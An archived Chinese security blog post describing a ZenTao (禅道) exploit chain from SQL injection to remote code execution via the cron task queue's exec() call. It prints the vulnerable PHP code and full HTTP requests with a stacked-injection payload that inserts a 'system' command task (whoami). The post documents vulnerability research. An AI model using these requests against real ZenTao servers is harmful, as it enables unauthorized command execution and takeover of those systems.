---
title: 浅析禅道利用第二弹之从SQLi到RCE
author: Y4tacker
blog_name: Y4tacker:Hacking The World!
blog_url: https://y4tacker.github.io/
source_url: https://y4tacker.github.io/2024/08/27/year/2024/8/%E7%A6%85%E9%81%93%E5%88%A9%E7%94%A8%E7%AC%AC%E4%BA%8C%E5%BC%B9%E4%B9%8B%E4%BB%8ESQLi%E5%88%B0RCE
published_at: '2024-08-27'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- PHP
- 禅道
summary: 正文初入书接上文，我们能任意执行SQL语句了，在代码中发现一个定时任务模块 为方便讲解我们先以admin身份登入后台，可以看到定时任务表面上只是执行对应模块下的方法，啥都不可控制 甚至当我们手动添加定时任务时，也只有自调用，通过抓包得到type为zentao
  窥探然而当我们仔细看代码实现时module/cron/con...
license: 版权归原作者所有
content_hash: sha256:5650b879a855ea18f21d5b0e2ea05af0cb97fbfc18f1a37f5592dc797db53732
---

> **原文标题**：浅析禅道利用第二弹之从SQLi到RCE
> **作者 / 博客**：Y4tacker（[Y4tacker:Hacking The World!](https://y4tacker.github.io/)）
> **原文链接**：<https://y4tacker.github.io/2024/08/27/year/2024/8/%E7%A6%85%E9%81%93%E5%88%A9%E7%94%A8%E7%AC%AC%E4%BA%8C%E5%BC%B9%E4%B9%8B%E4%BB%8ESQLi%E5%88%B0RCE>
> **发布日期**：2024-08-27 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 正文

### 初入

书接上文，我们能任意执行SQL语句了，在代码中发现一个定时任务模块

为方便讲解我们先以admin身份登入后台，可以看到定时任务表面上只是执行对应模块下的方法，啥都不可控制

![image-20240827232040983](./images/01.webp)

甚至当我们手动添加定时任务时，也只有自调用，通过抓包得到type为zentao

![image-20240827232159734](./images/02.webp)

### 窥探

然而当我们仔细看代码实现时`module/cron/control.php`

这里我第一个看到了一个比较有趣的调用，手动触发定时任务

![image-20240827232441176](./images/03.webp)

可以看到在消费任务时，查询所有状态为`wait`的任务传入`consumeTask`执行，不难发现当`type == 'system'`，调用了exec！！！

```php
public function consumeTasks(int $execId)
{
    while(true)
    {
        $this->cron->updateTime('consumer', $execId);

        /* Consume. */
        $task = $this->dao->select('*')->from(TABLE_QUEUE)->where('status')->eq('wait')->andWhere('command')->ne('')->orderBy('createdDate')->fetch();
        if(!$task) break;

        $this->consumeTask($execId, $task);
    }
}
```

我们继续看这个`consumeTask`，

```php
public function consumeTask(int $execId, object $task)
{
    /* Other executor may execute the task at the same time，so we mark execId and wait 500ms to check whether we own it. */
    $this->dao->clearCache();
    $this->dao->update(TABLE_QUEUE)->set('status')->eq('doing')->set('execId')->eq($execId)->where('id')->eq($task->id)->exec();
    usleep(500);

    $task = $this->dao->select('*')->from(TABLE_QUEUE)->where('id')->eq($task->id)->fetch();
    if($task->execId != $execId) return;

    /* Execution command. */
    $output = '';
    $return = '';

    unset($_SESSION['company']);
    unset($this->app->company);

    /* Mark that this request was triggered by the scheduled task, not by the user. */
    $_SESSION['fromCron'] = true;

    $this->loadModel('common');
    $this->common->setCompany();
    $this->common->loadConfigFromDB();

    try
    {
        if($task->type == 'zentao')
        {
            parse_str($task->command, $params);
            if(isset($params['moduleName']) and isset($params['methodName']))
            {
                $this->viewType = 'html';

                $this->app->loadLang($params['moduleName']);
                $this->app->loadConfig($params['moduleName']);
                $output = $this->fetch($params['moduleName'], $params['methodName']);
            }
        }
        elseif($task->type == 'system')
        {
            exec($task->command, $out, $return);
            if($out) $output = implode(PHP_EOL, $out);
        }
    }
    catch(EndResponseException $endResponseException)
    {
        $output = $endResponseException->getContent();
    }
    catch(Exception $e)
    {
        $output = $e;
    }

    $this->dao->update(TABLE_QUEUE)->set('status')->eq('done')->where('id')->eq($task->id)->exec();
    $this->dao->update(TABLE_CRON)->set('lastTime')->eq(date(DT_DATETIME1))->where('id')->eq($task->cron)->exec();

    $log = date('G:i:s') . " execute\ncronId: {$task->cron}\nexecId: $execId\ntaskId: {$task->id}\ncommand: {$task->command}\nreturn : $return\noutput : $output\n\n";
    $this->cron->logCron($log);

    return true;
}
```

然而在我激动的时候发现，计算器一直没弹出来，但看到上面log的操作把任务结果返回给我们了

### 终成

因此我们可以去执行一些命令手动去日志目录下验证是否成功执行

Step1(构造语句)：

```http
POST /zentao/my-preference HTTP/1.1
Host:
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Referer: http://xxxx/zentao/index.php
Content-Type: application/x-www-form-urlencoded
Content-Length: 293

edition=y4hacker&vision=y4';INSERT INTO  zt_queue(TYPE,command,cron,createdDate,execId) VALUE('system','whoami',1,CURRENT_TIME(),123456);#/../../open/rnd
```

Step2(触发SQL);

```http
GET /zentao/product-y4tacker HTTP/1.1
Host:
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Referer: http://xxxx/zentao/index.php
Content-Type: application/x-www-form-urlencoded
```

Step3(手动触发定时任务)

登陆后台时程序逻辑会触发一次，可以看到这里登录的是低权限账号，左侧功能页面基本啥操作都没有

![image-20240827233137490](./images/04.webp)

当然想要更稳定，直接手动执行也行(存在任务返回空白页面，不存在要执行的任务则返回创建任务页面)

![image-20240827233435895](./images/05.webp)

接下来去日志文件点开日志查看(方便博客查看，我删除了其他杂七杂八的命令)，果然执行成功了！

![image-20240827233534287](./images/06.webp)
